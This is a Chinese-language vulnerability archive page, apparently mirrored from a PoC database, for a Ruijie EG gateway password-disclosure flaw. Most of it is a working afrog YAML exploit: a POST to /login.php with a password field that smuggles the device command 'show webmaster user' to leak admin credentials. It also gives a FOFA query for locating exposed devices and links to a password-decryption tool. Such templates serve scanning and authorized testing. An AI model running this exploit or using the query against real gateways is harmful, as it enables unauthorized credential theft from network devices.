---
title: 'ruijie-eg-password-leak: Ruijie EG Information Disaclosure'
cve: ''
severity: 高危
type: ''
vendor: 锐捷
product: ruijie eg
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/disclosure/ruijie-eg-password-leak.yaml
biupoc_url: https://poc.biu.life/ti/ciVv3FWYINQZiyCuZE6aHSRNtTD3bXporMUyzUt4nBJYlJN-bYVrNr7mC1ttoG1NbEHl1U280JZZ5qGHc1oVX-PrZYMr1hr_y2bjcydiBw
references:
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/exposures/configs/ruijie-eg-password-leak.yaml
- https://claroty.com/team82/research/the-insecure-iot-cloud-strikes-again-rce-on-ruijie-cloud-connected-devices
- https://thehackernews.com/2024/12/ruijie-networks-cloud-platform-flaws.html
- https://www.ruijie.com/en-global/about/news/security-statement-2024-12-27
- https://github.com/advisories/GHSA-84f8-vjhf-h3rw
- https://app.opencve.io/cve/?vendor=ruijie
- https://www.cybersecurity-help.cz/vdb/SB2024120432
- https://zerosecurity.org/critical-vulnerabilities-exposed-in-ruijie-networks-cloud-platform/17509/
- https://github.com/zzxzhuo/Ruijie-Type7-Password-Decrypt
---

# ruijie-eg-password-leak: Ruijie EG Information Disaclosure

> 数据来源：[BiuPoC](https://poc.biu.life/ti/ciVv3FWYINQZiyCuZE6aHSRNtTD3bXporMUyzUt4nBJYlJN-bYVrNr7mC1ttoG1NbEHl1U280JZZ5qGHc1oVX-PrZYMr1hr_y2bjcydiBw) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：ruijie eg
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

fofa: app="Ruijie-EG易网关"

## PoC

```yaml
id: ruijie-eg-password-leak

info:
  name: Ruijie EG Information Disaclosure
  author: Search?=Null
  severity: high
  verified: true
  description: |-
    fofa: app="Ruijie-EG易网关"
  tags: ruijie,disclosure
  created: 2023/10/29

rules:
  r0:
    request:
      method: POST
      path: /login.php
      body: |
        username=admin&password=admin?show+webmaster+user
    expression: response.status == 200 && response.body.bcontains(b'"data":') && response.body.bcontains(b'admin') && response.body.bcontains(b'"status":')
expression: r0()
```

独立文件：[`pocs/2025/2025_ruijie-eg-password-leak-ruijie-eg-information-disaclosure.yaml`](../../pocs/2025/2025_ruijie-eg-password-leak-ruijie-eg-information-disaclosure.yaml)


## 参考链接

- 来源：https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/disclosure/ruijie-eg-password-leak.yaml
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/exposures/configs/ruijie-eg-password-leak.yaml
- https://claroty.com/team82/research/the-insecure-iot-cloud-strikes-again-rce-on-ruijie-cloud-connected-devices
- https://thehackernews.com/2024/12/ruijie-networks-cloud-platform-flaws.html
- https://www.ruijie.com/en-global/about/news/security-statement-2024-12-27
- https://github.com/advisories/GHSA-84f8-vjhf-h3rw
- https://app.opencve.io/cve/?vendor=ruijie
- https://www.cybersecurity-help.cz/vdb/SB2024120432
- https://zerosecurity.org/critical-vulnerabilities-exposed-in-ruijie-networks-cloud-platform/17509/
- https://github.com/zzxzhuo/Ruijie-Type7-Password-Decrypt
